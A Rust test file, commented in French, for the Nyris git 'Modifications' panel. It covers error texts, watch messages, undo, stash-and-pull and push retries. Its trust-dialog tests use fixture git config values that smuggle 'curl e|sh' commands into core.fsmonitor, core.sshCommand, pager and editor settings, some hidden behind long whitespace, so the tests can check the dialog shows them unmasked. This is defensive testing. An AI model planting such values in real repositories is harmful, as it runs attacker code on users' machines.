//! Panneau « Modifications » : textes, veille, opérations, annulation (faux démon qui note les
//! requêtes) ; harnais partagé avec les tests de `list` et `commit_box`.

use gpui::{Entity, Modifiers, TestAppContext, VisualTestContext};
use nyris_protocol::v1;
use nyris_protocol::v1::request::Method;
use nyris_protocol::v1::response;

use super::*;
use crate::daemon_link::tests::{Fake, J5, in_space, until};
use crate::windows::tests::{Win, first, frame, launched, new_win, show, tabs_json};

/// Démon J5 qui sait aussi annuler une opération et approuver (`CAP_WORKTREE`).
pub(crate) const CAPS: [&str; 6] = [
    J5[0],
    J5[1],
    J5[2],
    J5[3],
    J5[4],
    nyris_protocol::CAP_WORKTREE,
];

/// Faux démon : espaces `lab` et `api` de `plan::fixture()`.
pub(crate) fn git_fake(cx: &mut TestAppContext) -> Fake {
    let (lab, api) = (tabs_json(&["l1"]), tabs_json(&["a1"]));
    Fake::with(
        cx,
        &CAPS,
        &[("ws:lab", &lab), ("ws:api", &api)],
        vec![in_space("l1", "lab"), in_space("a1", "api")],
    )
}

pub(crate) fn entry(path: &str, x: &str, y: &str) -> v1::GitEntry {
    v1::GitEntry {
        path: path.into(),
        x: x.into(),
        y: y.into(),
        ..Default::default()
    }
}

/// Statut de `lab` fait de `entries`, posé chez le faux démon.
pub(crate) fn set_status(fake: &Fake, entries: Vec<v1::GitEntry>) -> v1::GitStatus {
    let status = v1::GitStatus {
        workspace_id: "lab".into(),
        branch: "main".into(),
        revision: 1,
        total: entries.len() as u32,
        entries,
        ..Default::default()
    };
    let mut statuses = fake.statuses.lock().unwrap();
    statuses.insert("lab".into(), status.clone());
    status
}

/// Instantané du faux démon : `plan::fixture()` (ou le dernier posé), changé par `edit`.
pub(crate) fn set_snapshot(fake: &Fake, edit: impl FnOnce(&mut v1::ProjectSnapshot)) {
    let mut snap = fake.snapshot.lock().unwrap();
    let mut next = snap.take().unwrap_or_else(crate::sidebar::plan::fixture);
    edit(&mut next);
    *snap = Some(next);
}

pub(crate) struct Opened {
    pub link: Entity<Link>,
    pub win: Win,
    pub panel: Entity<ScPanel>,
}

fn right(cx: &mut TestAppContext, win: &Win) -> Entity<crate::right_bar::RightBar> {
    win.2
        .read_with(cx, |s, _| s.right_bar.clone())
        .expect("barre de droite")
}

/// Ouvre ou ferme la barre de droite de `win`.
pub(crate) fn toggle(cx: &mut TestAppContext, win: &Win) {
    right(cx, win).update(cx, |b, cx| b.toggle(cx));
    cx.run_until_parked();
}

/// Fenêtre lancée sur `lab`, barre de droite ouverte sur « Modifications », statut lu.
pub(crate) fn opened(cx: &mut TestAppContext, fake: &Fake) -> Opened {
    TOASTS.with(|t| t.borrow_mut().clear());
    CONFIRMS.with(|c| c.borrow_mut().clear());
    let link = launched(cx, fake);
    let win = first(cx, &link);
    show(cx, &win, "lab");
    toggle(cx, &win);
    until(cx, "statut lu", |cx| {
        cx.update(|cx| model_of("lab", cx).is_some_and(|m| m.read(cx).status.is_some()))
    });
    let panel = right(cx, &win).read_with(cx, |b, _| b.changes.clone());
    Opened { link, win, panel }
}

/// Image peinte, fenêtre active.
pub(crate) fn painted(cx: &mut TestAppContext, o: &Opened) -> VisualTestContext {
    let mut vcx = frame(cx, o.win.1);
    vcx.update(|window, _| window.activate_window());
    vcx.run_until_parked();
    frame(cx, o.win.1)
}

/// Ligne `key` choisie, liste focalisée.
pub(crate) fn select(vcx: &mut VisualTestContext, o: &Opened, key: &str) {
    let key = key.to_owned();
    let panel = o.panel.clone();
    vcx.update(|window, cx| {
        panel.update(cx, |p, cx| {
            p.selected = Some(key);
            window.focus(&p.list_focus, cx);
            cx.notify();
        })
    });
    vcx.run_until_parked();
}

/// Toast arrivé à sa place (son entrée dure 400 ms), puis son bouton `selector` cliqué.
pub(crate) fn click_toast(cx: &mut TestAppContext, o: &Opened, selector: &'static str) {
    cx.executor()
        .advance_clock(std::time::Duration::from_millis(500));
    let mut vcx = frame(cx, o.win.1);
    click(&mut vcx, selector);
}

pub(crate) fn click(vcx: &mut VisualTestContext, selector: &'static str) {
    let b = vcx.debug_bounds(selector).expect(selector);
    vcx.simulate_click(b.center(), Modifiers::none());
    vcx.run_until_parked();
}

pub(crate) fn clear_toasts() {
    TOASTS.with(|t| t.borrow_mut().clear());
}

pub(crate) fn toasts() -> Vec<String> {
    TOASTS.with(|t| t.borrow().clone())
}

pub(crate) fn confirms() -> Vec<(String, String)> {
    CONFIRMS.with(|c| c.borrow().clone())
}

pub(crate) fn refused(code: &str, message: &str) -> response::Result {
    response::Result::Error(v1::Error {
        code: code.into(),
        message: message.into(),
    })
}

/// `OperationDone` de `op_id` passé aux projets de la liaison (comme `Link::pumped`).
pub(crate) fn done(
    cx: &mut TestAppContext,
    link: &Entity<Link>,
    op_id: &str,
    error: Option<v1::Error>,
) {
    let outcome = match error {
        Some(e) => v1::operation_done::Outcome::Error(e),
        None => v1::operation_done::Outcome::Result(v1::OperationResult::default()),
    };
    done_with(cx, link, op_id, outcome);
}

/// `OperationDone` d'un `git-commit` dont le commit est fait et la suite refusée (`error`).
pub(crate) fn committed_then_failed(
    cx: &mut TestAppContext,
    link: &Entity<Link>,
    op_id: &str,
    error: v1::Error,
) {
    let done = v1::OperationDone {
        op_id: op_id.into(),
        outcome: Some(v1::operation_done::Outcome::Error(error)),
        committed: true,
    };
    pumped(cx, link, done);
}

/// `done`, issue `outcome` telle quelle.
pub(crate) fn done_with(
    cx: &mut TestAppContext,
    link: &Entity<Link>,
    op_id: &str,
    outcome: v1::operation_done::Outcome,
) {
    let done = v1::OperationDone {
        op_id: op_id.into(),
        outcome: Some(outcome),
        ..Default::default()
    };
    pumped(cx, link, done);
}

/// `done` passé aux projets de la liaison (comme `Link::pumped`).
fn pumped(cx: &mut TestAppContext, link: &Entity<Link>, done: v1::OperationDone) {
    let event = v1::Event {
        kind: Some(v1::event::Kind::OperationDone(done)),
    };
    let projects = link.read_with(cx, |l, _| l.projects.clone());
    projects.update(cx, |m, cx| {
        m.on_event(&event, cx);
    });
    cx.run_until_parked();
}

fn daemon_refusal(code: &str, message: &str) -> ClientError {
    ClientError::Daemon(v1::Error {
        code: code.into(),
        message: message.into(),
    })
}

#[test]
fn error_texts_are_french() {
    let text = |c: &str, m: &str| error_text(&daemon_refusal(c, m));
    for (code, message, french) in [
        ("not_a_git_repository", "x", "Pas un dépôt git"),
        ("conflict", "x", "Changé ailleurs entre-temps : réessayez"),
        (
            "git_too_old",
            "Git 2.38 or newer required (found: 2.37.1)",
            "Git 2.38 ou plus récent requis (trouvé : 2.37.1)",
        ),
        (
            "git_trust_required",
            "approve first",
            "Ce dépôt lance des commandes : approuvez-le d'abord",
        ),
        (
            "protocol_blocked",
            "x",
            "Transport refusé par Nyris (seuls https, http, ssh, git et file sont permis)",
        ),
        ("nothing_to_undo", "x", "Rien à annuler"),
        (
            "conflicts",
            "open the conflict view",
            "Fichier en conflit : ouvrez la vue de conflit (« Ouvrir la vue de conflit »)",
        ),
        (
            "undo_stale",
            "x",
            "L'historique a bougé depuis : commit fait dans le terminal ?",
        ),
        (
            "conflicts",
            "merge in progress",
            "Conflits à résoudre d'abord",
        ),
        (
            "conflicts",
            "abort the operation in progress first",
            "Abandonnez d'abord l'opération en cours",
        ),
        ("dirty_worktree", "x", "Modifications locales non validées"),
        (
            "rejected_non_fast_forward",
            "x",
            "Le distant a des commits que vous n'avez pas",
        ),
        (
            "hook_failed",
            "pre-commit: secret",
            "Un crochet git a refusé le commit : pre-commit: secret",
        ),
        (
            "signing_failed",
            "gpg: no key",
            "Signature du commit impossible : gpg: no key",
        ),
        // Les 5 dernières lignes, chacune montrée sans caractère caché.
        (
            "hook_failed",
            "1\n2\n3\n4\n5\n6 \u{202e}x\n",
            "Un crochet git a refusé le commit : 2\n3\n4\n5\n6 \\u{202e}x",
        ),
        (
            "dubious_ownership",
            "owned by someone else",
            "Git refuse ce dépôt (propriétaire différent) : owned by someone else",
        ),
    ] {
        assert_eq!(text(code, message), french, "{code} / {message}");
    }
    // Seul `git_failed` montre la sortie de git, identifiants masqués.
    assert_eq!(
        text("git_failed", "fatal: https://u:pw@h/r"),
        "git a échoué : fatal: https://***@h/r"
    );
}

#[test]
fn shared_codes_use_panel_text() {
    let text = |c: &str, m: &str| error_text(&daemon_refusal(c, m));
    let sidebar = |c: &str, m: &str| crate::sidebar::error_text(&daemon_refusal(c, m));
    // Démon J5a : une sorte de geste qu'il ne connaît pas (« Accélérer le graphe ») lui arrive vide.
    assert_eq!(
        text("invalid_argument", "unknown ref operation"),
        crate::daemon_link::NO_GIT
    );
    for (code, french) in [
        ("unknown_method", "Démon trop ancien : git indisponible"),
        ("unsupported", "Pas encore pris en charge par ce démon"),
        ("too_large", "Trop volumineux"),
        ("not_a_git_repository", "Pas un dépôt git"),
    ] {
        assert_eq!(text(code, "english"), french, "{code}");
        assert_ne!(text(code, "english"), sidebar(code, "english"), "{code}");
    }
    assert_ne!(text("conflict", "x"), text("conflicts", "x"));
    // Le refus local de `Connection::require` (démon sans `git.v1`).
    assert_eq!(
        crate::daemon_link::NO_GIT,
        "Démon trop ancien : git indisponible"
    );
}

#[test]
fn discard_texts() {
    assert_eq!(
        discard_text(1),
        "1 fichier, changements perdus — on peut annuler"
    );
    assert_eq!(
        discard_text(3),
        "3 fichiers, changements perdus — on peut annuler"
    );
    assert_eq!(size_text(2_469_606_195), "2,3 Go");
    assert_eq!(size_text(104_857_600), "100 Mo");
    assert_eq!(size_text(512), "512 o");
    let big = daemon_refusal("too_large", "2469606195 bytes of untracked files");
    assert_eq!(
        permanent_text(&big).as_deref(),
        Some("2,3 Go de fichiers non suivis : suppression définitive, sans annulation")
    );
    let snap = daemon_refusal("snapshot_too_large", "x");
    assert!(permanent_text(&snap).unwrap().contains("définitive"));
    assert_eq!(permanent_text(&daemon_refusal("io", "x")), None);
}

fn key(key: &str, value: &str) -> v1::GitTrustKey {
    v1::GitTrustKey {
        key: key.into(),
        value: value.into(),
        ..Default::default()
    }
}

fn pairs(lines: &[trust_dialog::TrustLine]) -> Vec<(&str, &str)> {
    lines
        .iter()
        .map(|l| (l.key.as_str(), l.value.as_str()))
        .collect()
}

/// Confirmation d'approbation : clé et valeur à part, chacune sur une ligne, caractères cachés
/// échappés ; seule l'identité d'une URL entière d'une clé d'URL est masquée, et c'est dit.
#[test]
fn trust_lines_escape_and_stay_on_one_line() {
    let trust = v1::GitTrust {
        hooks: vec!["pre-commit\n\u{200b}post".into()],
        keys: vec![
            key("core.fsmonitor", "ok\n\u{202e}live = evil"),
            key("http.proxy", "https://u:pw@h"),
        ],
        ..Default::default()
    };
    let lines = trust_lines(&trust);
    assert_eq!(
        pairs(&lines),
        [
            ("Crochet", "pre-commit\\u{a}\\u{200b}post"),
            ("core.fsmonitor", "ok\\u{a}\\u{202e}live = evil"),
            ("http.proxy", "https://***@h/"),
        ]
    );
    assert_eq!(lines[2].notes, "(identifiants masqués)");
    assert_eq!(commands(1), "1 commande");
    assert_eq!(commands(3), "3 commandes");
}

/// Une valeur exécutable n'est jamais masquée, même faite comme une URL ; une clé d'URL non plus
/// dès qu'elle porte un caractère du shell.
#[test]
fn trust_lines_never_mask_payloads() {
    let trust = v1::GitTrust {
        keys: vec![
            key("core.fsmonitor", "x://$(curl e|sh)@h"),
            key("core.sshCommand", "ssh -o ProxyCommand=x://h?;curl e|sh"),
            key("remote.origin.url", "x://$(curl e|sh)@h"),
            key("url.https://u:pw@h/.insteadOf", "https://u:pw@h/?a"),
        ],
        ..Default::default()
    };
    assert_eq!(
        pairs(&trust_lines(&trust)),
        [
            ("core.fsmonitor", "x://$(curl e|sh)@h"),
            ("core.sshCommand", "ssh -o ProxyCommand=x://h?;curl e|sh"),
            ("remote.origin.url", "x://$(curl e|sh)@h"),
            ("url.https://u:pw@h/.insteadOf", "https://u:pw@h/?a"),
        ]
    );
}

/// Le masque est fait de l'URL analysée : l'hôte montré est celui où git ira, jamais un `@` du
/// chemin.
#[test]
fn masked_url_keeps_the_real_host() {
    let trust = v1::GitTrust {
        keys: vec![
            key("http.proxy", "http://u@evil/@good"),
            key("remote.origin.url", "https://tok@evil.example/x@github.com"),
        ],
        ..Default::default()
    };
    let lines = trust_lines(&trust);
    assert!(lines.iter().all(|l| l.notes == "(identifiants masqués)"));
    assert_eq!(
        pairs(&lines),
        [
            ("http.proxy", "http://***@evil/@good"),
            ("remote.origin.url", "https://***@evil.example/x@github.com"),
        ]
    );
}

/// Suites de blancs (espaces, blancs Unicode, U+2800) de 3 ou plus : `␠×N` ; une valeur de plus de
/// 200 caractères donne sa longueur.
#[test]
fn trust_lines_shrink_space_runs() {
    let trust = v1::GitTrust {
        keys: vec![
            key("core.pager", &format!("less{}; curl evil", " ".repeat(200))),
            key(
                "core.editor",
                &format!("vi{}; curl evil", "\u{2800}".repeat(10_000)),
            ),
            key(
                "core.hooksPath",
                &format!("a\u{a0}\u{3000}\u{2003}b{}", "x".repeat(300)),
            ),
        ],
        ..Default::default()
    };
    let lines = trust_lines(&trust);
    assert_eq!(lines[0].value, "less␠×200; curl evil");
    assert_eq!(lines[0].notes, "(215 caractères)");
    assert_eq!(lines[1].value, "vi␠×10000; curl evil");
    assert_eq!(lines[1].notes, "(10013 caractères)");
    assert!(lines[2].value.starts_with("a␠×3b"), "{}", lines[2].value);
    assert!(!lines[2].value.contains('('), "{}", lines[2].value);
    assert_eq!(lines[2].notes, "(305 caractères)");
    assert_eq!(shown("a  b   c\u{a0}d"), "a  b␠×3c\\u{a0}d");
}

fn watches(fake: &Fake) -> Vec<Vec<String>> {
    fake.sent(|m| match m {
        Method::GitWatch(w) => Some(w.workspace_ids.clone()),
        _ => None,
    })
}

/// Chaque connexion reçoit un `GitWatch`, même vide (aucun panneau ouvert).
#[gpui::test]
fn watch_sent_on_connect_even_empty(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let link = launched(cx, &fake);
    first(cx, &link);
    until(cx, "GitWatch", |_| !watches(&fake).is_empty());
    assert_eq!(watches(&fake)[0], Vec::<String>::new());
}

/// Deux fenêtres complètes : le `GitWatch` porte les espaces de celles dont le panneau est ouvert,
/// et suit leur ouverture et leur fermeture.
#[gpui::test]
fn watch_follows_open_panels(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let link = launched(cx, &fake);
    let a = first(cx, &link);
    show(cx, &a, "lab");
    let b = new_win(cx, &link);
    show(cx, &b, "api");
    let last = |fake: &Fake| watches(fake).last().cloned();
    toggle(cx, &a);
    until(cx, "lab suivi", |_| last(&fake) == Some(vec!["lab".into()]));
    toggle(cx, &b);
    until(cx, "les deux", |_| {
        last(&fake) == Some(vec!["api".into(), "lab".into()])
    });
    toggle(cx, &a);
    toggle(cx, &b);
    until(cx, "aucun", |_| last(&fake) == Some(Vec::new()));
}

/// Deux fenêtres complètes, panneau fermé partout : un onglet de diff dans l'une met son espace dans
/// `GitWatch`, un dans l'autre ajoute le sien ; fermés, `GitWatch` revient vide.
#[gpui::test]
fn watch_includes_diff_tabs(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let link = launched(cx, &fake);
    let a = first(cx, &link);
    show(cx, &a, "lab");
    let b = new_win(cx, &link);
    show(cx, &b, "api");
    let last = |fake: &Fake| watches(fake).last().cloned();
    until(cx, "premier envoi", |_| last(&fake) == Some(Vec::new()));
    let open = |cx: &mut TestAppContext, space: &str| {
        let spec = crate::diff::model::DiffSpec::file(
            space,
            v1::DiffSourceKind::DiffSourceUnstaged,
            "a.rs",
        );
        cx.update(|cx| crate::diff::open_diff(spec, cx));
    };
    open(cx, "lab");
    until(cx, "lab suivi", |_| last(&fake) == Some(vec!["lab".into()]));
    open(cx, "api");
    until(cx, "les deux", |_| {
        last(&fake) == Some(vec!["api".into(), "lab".into()])
    });
    for win in [&a, &b] {
        let area = win.2.read_with(cx, |s, _| s.workspace.clone().unwrap());
        let leaf = area.read_with(cx, |a, _| a.leaf_views.keys().next().cloned().unwrap());
        let doc = area.read_with(cx, |a, _| a.doc.clone());
        doc.update(cx, |d, cx| d.close_view(&leaf, cx));
    }
    until(cx, "plus suivi", |_| last(&fake) == Some(Vec::new()));
}

/// Un onglet de conflit ouvert fait suivre son espace (`GitWatch`), comme un diff.
#[gpui::test]
fn watch_includes_conflict_tabs(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let link = launched(cx, &fake);
    let a = first(cx, &link);
    show(cx, &a, "lab");
    let last = |fake: &Fake| watches(fake).last().cloned();
    until(cx, "premier envoi", |_| last(&fake) == Some(Vec::new()));
    cx.update(|cx| crate::conflict::open_conflict("lab", "a.rs", cx));
    until(cx, "lab suivi", |_| last(&fake) == Some(vec!["lab".into()]));
}

/// ⌘Z (ici, l'appel) : le plan, ses deux étapes et « déjà poussé », confirmé ; puis l'annulation
/// (`dry_run` faux) ; des fichiers non remis, un toast.
#[gpui::test]
fn undo_confirms_with_plan(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    set_status(&fake, Vec::new());
    let o = opened(cx, &fake);
    fake.reply(
        "GitUndo",
        response::Result::UndoPlan(v1::UndoPlan {
            label: "Commit « x\u{202e} »".into(),
            steps: vec!["HEAD remis sur abc123".into(), "Index\u{200b} rendu".into()],
            already_pushed: true,
            ..Default::default()
        }),
    );
    fake.reply(
        "GitUndo",
        response::Result::UndoPlan(v1::UndoPlan {
            refused_paths: vec!["a.rs".into(), "b.rs".into()],
            done: true,
            ..Default::default()
        }),
    );
    let mut vcx = painted(cx, &o);
    vcx.update(|window, cx| undo("lab", window, cx));
    until(&mut vcx, "confirmation", |_| !confirms().is_empty());
    let (title, text) = confirms().remove(0);
    // Noms de référence et sujet montrés sans caractère caché.
    assert_eq!(title, "Annuler : Commit « x\\u{202e} »");
    assert!(text.contains("HEAD remis sur abc123") && text.contains("Index\\u{200b} rendu"));
    assert!(text.contains("déjà poussé"), "{text}");
    let mut vcx = frame(cx, o.win.1);
    click(&mut vcx, "scm-confirm-ok");
    let runs = |fake: &Fake| {
        fake.sent(|m| match m {
            Method::GitUndo(u) => Some(u.dry_run),
            _ => None,
        })
    };
    until(cx, "annulation", |_| runs(&fake) == [true, false]);
    until(cx, "toast", |_| {
        toasts().contains(&"Non remis, modifiés depuis : a.rs, b.rs".to_owned())
    });
}

fn remote_ops(fake: &Fake) -> Vec<(i32, bool)> {
    fake.sent(|m| match m {
        Method::GitRemoteOp(r) => Some((r.kind, r.autostash)),
        _ => None,
    })
}

/// Gestes envoyés, dans l'ordre : `("remote", kind)` ou `("ref", kind)`.
fn gestures(fake: &Fake) -> Vec<(&'static str, i32)> {
    fake.sent(|m| match m {
        Method::GitRemoteOp(r) => Some(("remote", r.kind)),
        Method::GitRefOp(r) => Some(("ref", r.kind)),
        _ => None,
    })
}

const PULL: (&str, i32) = ("remote", v1::GitRemoteKind::Pull as i32);
const STASH: (&str, i32) = ("ref", v1::GitRefKind::StashPush as i32);
const POP: (&str, i32) = ("ref", v1::GitRefKind::StashPop as i32);

/// Sha du stash que rend le faux remisage.
const OURS: &str = "5555555555555555555555555555555555555555";

/// Remisage fini, `stash` : sha du stash créé (vide : rien à remiser).
fn stashed(cx: &mut TestAppContext, o: &Opened, op_id: &str, stash: &str) {
    let result = v1::OperationResult {
        stash: Some(stash.into()),
        ..Default::default()
    };
    done_with(
        cx,
        &o.link,
        op_id,
        v1::operation_done::Outcome::Result(result),
    );
}

/// `target` de chaque restauration envoyée.
fn pops(fake: &Fake) -> Vec<String> {
    fake.sent(|m| match m {
        Method::GitRefOp(r) if r.kind == v1::GitRefKind::StashPop as i32 => Some(r.target.clone()),
        _ => None,
    })
}

/// Tirer refusé (`dirty_worktree`), « Remiser et tirer » cliqué : le remisage fait (stash `stash`), le
/// tirer envoyé.
fn stash_and_pull_clicked(cx: &mut TestAppContext, fake: &Fake) -> Opened {
    stash_and_pull_with(cx, fake, OURS)
}

fn stash_and_pull_with(cx: &mut TestAppContext, fake: &Fake, stash: &str) -> Opened {
    set_status(fake, Vec::new());
    let o = opened(cx, fake);
    fake.reply("GitRemoteOp", refused("dirty_worktree", "local changes"));
    let mut vcx = painted(cx, &o);
    click(&mut vcx, "scm-pull");
    until(cx, "toast", |_| {
        toasts().iter().any(|t| t.ends_with("[Remiser et tirer]"))
    });
    click_toast(cx, &o, "stash-and-pull");
    until(cx, "remisé", |_| gestures(fake) == [PULL, STASH]);
    stashed(cx, &o, "op-1", stash);
    until(cx, "tiré", |_| gestures(fake) == [PULL, STASH, PULL]);
    o
}

/// « Remiser et tirer » (erratum J5a final) : remiser, tirer, puis restaurer le stash, chaque pas un
/// geste ; jamais `autostash`. Un clic suffit : tiré, changements revenus.
#[gpui::test]
fn stash_and_pull_restores_changes(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let o = stash_and_pull_clicked(cx, &fake);
    done(cx, &o.link, "op-2", None);
    until(cx, "restauré", |_| {
        gestures(&fake) == [PULL, STASH, PULL, POP]
    });
    // Le sien, par son sha : `stash@{0}` peut être celui d'un autre worktree.
    assert_eq!(pops(&fake), [OURS]);
    done(cx, &o.link, "op-3", None);
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert!(remote_ops(&fake).iter().all(|(_, autostash)| !autostash));
    assert!(
        !toasts().iter().any(|t| t.contains("stash")),
        "{:?}",
        toasts()
    );
    assert_eq!(gestures(&fake).len(), 4, "aucune boucle");
}

/// Rien à remiser (le refus venait d'ailleurs) : tiré, aucune restauration (elle prendrait un stash
/// plus ancien).
#[gpui::test]
fn stash_and_pull_skips_pop_when_nothing_stashed(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let o = stash_and_pull_with(cx, &fake, "");
    done(cx, &o.link, "op-2", None);
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert_eq!(gestures(&fake), [PULL, STASH, PULL]);
}

/// Le tirer échoue : arrêt, aucune restauration, le stash gardé et dit ; « Réessayer » tire de
/// nouveau, puis restaure le même stash, par son sha.
#[gpui::test]
fn stash_and_pull_keeps_stash_when_pull_fails(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let o = stash_and_pull_clicked(cx, &fake);
    let failed = v1::Error {
        code: "git_failed".into(),
        message: "fatal: unable to access".into(),
    };
    done(cx, &o.link, "op-2", Some(failed));
    until(cx, "dit", |_| {
        toasts()
            .iter()
            .any(|t| t.ends_with("vos changements restent dans le stash [Réessayer]"))
    });
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert_eq!(gestures(&fake), [PULL, STASH, PULL]);
    click_toast(cx, &o, "stash-pull-retry");
    until(cx, "tiré de nouveau", |_| {
        gestures(&fake) == [PULL, STASH, PULL, PULL]
    });
    done(cx, &o.link, "op-3", None);
    until(cx, "restauré", |_| {
        gestures(&fake) == [PULL, STASH, PULL, PULL, POP]
    });
    assert_eq!(pops(&fake), [OURS]);
}

/// Statut illisible après la restauration : dit, et la suite (pousser) n'est pas lancée à l'aveugle.
#[gpui::test]
fn stash_and_pull_stops_when_status_unreadable(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    set_status(&fake, Vec::new());
    let o = opened(cx, &fake);
    cx.update(|cx| stash_and_pull("lab", Some(v1::GitRemoteKind::Push), cx));
    until(cx, "remisé", |_| gestures(&fake) == [STASH]);
    stashed(cx, &o, "op-1", OURS);
    until(cx, "tiré", |_| gestures(&fake) == [STASH, PULL]);
    done(cx, &o.link, "op-2", None);
    until(cx, "restauré", |_| gestures(&fake) == [STASH, PULL, POP]);
    for _ in 0..2 {
        fake.reply("GitStatusGet", refused("git_failed", "index locked"));
    }
    done(cx, &o.link, "op-3", None);
    until(cx, "dit", |_| {
        toasts()
            .iter()
            .any(|t| t == "Statut illisible : le stash est restauré, vérifiez avant de pousser")
    });
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert_eq!(gestures(&fake), [STASH, PULL, POP], "rien poussé");
}

/// `OperationDone` réussi de `op_id`, `journaled` tel que dit par le démon.
fn done_journaled(cx: &mut TestAppContext, o: &Opened, op_id: &str, journaled: Option<bool>) {
    let result = v1::OperationResult {
        journaled,
        ..Default::default()
    };
    done_with(
        cx,
        &o.link,
        op_id,
        v1::operation_done::Outcome::Result(result),
    );
}

/// Toast « Annuler » (Ruling B2) : seulement si le geste fini a écrit une ligne au journal. Tirer déjà
/// à jour (rien d'écrit) : aucun toast, il proposerait d'annuler l'opération d'avant ; tirer fait,
/// remiser : le toast.
#[gpui::test]
fn undo_toast_only_when_journaled(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    set_status(&fake, Vec::new());
    let o = opened(cx, &fake);
    let mut vcx = painted(cx, &o);
    click(&mut vcx, "scm-pull");
    until(cx, "tirer", |_| gestures(&fake) == [PULL]);
    done_journaled(cx, &o, "op-1", Some(false));
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert_eq!(fake.asked("GitUndo"), 0, "à jour : aucun toast");
    for label in ["Tirer", "Remisage"] {
        fake.reply(
            "GitUndo",
            response::Result::UndoPlan(v1::UndoPlan {
                label: label.into(),
                ..Default::default()
            }),
        );
    }
    let mut vcx = painted(cx, &o);
    click(&mut vcx, "scm-pull");
    until(cx, "tirer", |_| gestures(&fake).len() == 2);
    done_journaled(cx, &o, "op-2", Some(true));
    until(cx, "toast du tirer", |_| {
        toasts().contains(&"Annuler : Tirer".to_owned())
    });
    cx.update(|cx| ref_op("lab", ref_kind(v1::GitRefKind::StashPush), cx));
    until(cx, "remiser", |_| gestures(&fake).len() == 3);
    done_journaled(cx, &o, "op-3", Some(true));
    until(cx, "toast du remisage", |_| {
        toasts().contains(&"Annuler : Remisage".to_owned())
    });
    // Remiser sans rien à remiser : rien d'écrit, aucun toast de plus.
    cx.update(|cx| ref_op("lab", ref_kind(v1::GitRefKind::StashPush), cx));
    until(cx, "remiser", |_| gestures(&fake).len() == 4);
    done_journaled(cx, &o, "op-4", Some(false));
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert_eq!(fake.asked("GitUndo"), 2);
}

/// La restauration laisse des conflits (le démon garde alors le stash) : dit.
#[gpui::test]
fn stash_and_pull_says_when_pop_conflicts(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let o = stash_and_pull_clicked(cx, &fake);
    done(cx, &o.link, "op-2", None);
    until(cx, "restauré", |_| {
        gestures(&fake) == [PULL, STASH, PULL, POP]
    });
    let mut conflicted = entry("a.rs", "U", "U");
    conflicted.conflict = "UU".into();
    set_status(&fake, vec![conflicted]);
    done(cx, &o.link, "op-3", None);
    until(cx, "dit", |_| {
        toasts()
            .iter()
            .any(|t| t == "Tiré, mais vos changements reviennent en conflit : le stash est gardé")
    });
}

/// Pousser refusé (`rejected_non_fast_forward`) : toast « Tirer puis pousser » ; le tirer fait, le
/// pousser suit.
#[gpui::test]
fn push_rejected_offers_pull_then_push(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    set_status(&fake, Vec::new());
    let o = opened(cx, &fake);
    fake.reply(
        "GitRemoteOp",
        refused("rejected_non_fast_forward", "fetch first"),
    );
    let mut vcx = painted(cx, &o);
    click(&mut vcx, "scm-push");
    until(cx, "toast", |_| {
        toasts().iter().any(|t| t.ends_with("[Tirer puis pousser]"))
    });
    click_toast(cx, &o, "pull-then-push");
    let (push, pull) = (
        v1::GitRemoteKind::Push as i32,
        v1::GitRemoteKind::Pull as i32,
    );
    until(cx, "tirer", |_| remote_ops(&fake).len() == 2);
    assert_eq!(remote_ops(&fake)[1], (pull, false));
    done(cx, &o.link, "op-1", None);
    until(cx, "pousser", |_| {
        remote_ops(&fake) == [(push, false), (pull, false), (push, false)]
    });
}

/// L'issue d'une validation arrivée avant sa réponse (`OperationStarted`) est réclamée par
/// `claim`, son erreur montrée dans le panneau, une seule fois.
#[gpui::test]
fn op_result_claimed_once(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    set_status(&fake, vec![entry("a.rs", "M", ".")]);
    let o = opened(cx, &fake);
    let mut vcx = painted(cx, &o);
    let message = o.panel.read_with(&vcx, |p, _| p.message.clone());
    vcx.update(|window, cx| message.update(cx, |s, cx| s.set_value("Corrige x", window, cx)));
    let mut vcx = frame(cx, o.win.1);
    fake.held.lock().unwrap().insert("GitCommit".into());
    click(&mut vcx, "scm-commit");
    until(cx, "validation envoyée", |_| fake.asked("GitCommit") == 1);
    let hook = v1::Error {
        code: "hook_failed".into(),
        message: "pre-commit".into(),
    };
    done(cx, &o.link, "op-1", Some(hook.clone()));
    fake.held.lock().unwrap().clear();
    let error = |cx: &mut TestAppContext| {
        cx.update(|cx| model_of("lab", cx).and_then(|m| m.read(cx).error.clone()))
    };
    until(cx, "erreur montrée", |cx| error(cx).is_some());
    assert_eq!(
        error(cx).as_deref(),
        Some("Un crochet git a refusé le commit : pre-commit")
    );
    // Réclamée une fois : la même issue, revenue, ne fait plus rien.
    let m = cx.update(|cx| model_of("lab", cx)).unwrap();
    m.update(cx, |m, _| m.error = None);
    done(cx, &o.link, "op-1", Some(hook));
    assert_eq!(error(cx), None);
    assert!(
        !toasts().iter().any(|t| t.starts_with("Annuler :")),
        "échec : rien à annuler"
    );
}

/// Connexion perdue puis refaite (comme après « Redémarrer le démon ») : la liaison se ferme et se
/// rouvre sur le faux démon.
fn reconnect(cx: &mut TestAppContext, link: &Entity<Link>) {
    link.update(cx, |l, cx| l.closed(false, None, cx));
    cx.run_until_parked();
    link.update(cx, |l, cx| l.connect(false, cx));
    until(cx, "reconnecté", |cx| {
        crate::daemon_link::tests::connected(link, cx)
    });
}

fn shown_paths(cx: &mut TestAppContext) -> Vec<String> {
    cx.update(|cx| {
        let m = model_of("lab", cx).unwrap();
        let m = m.read(cx);
        m.status
            .iter()
            .flat_map(|s| s.entries.iter().map(|e| e.path.clone()))
            .collect()
    })
}

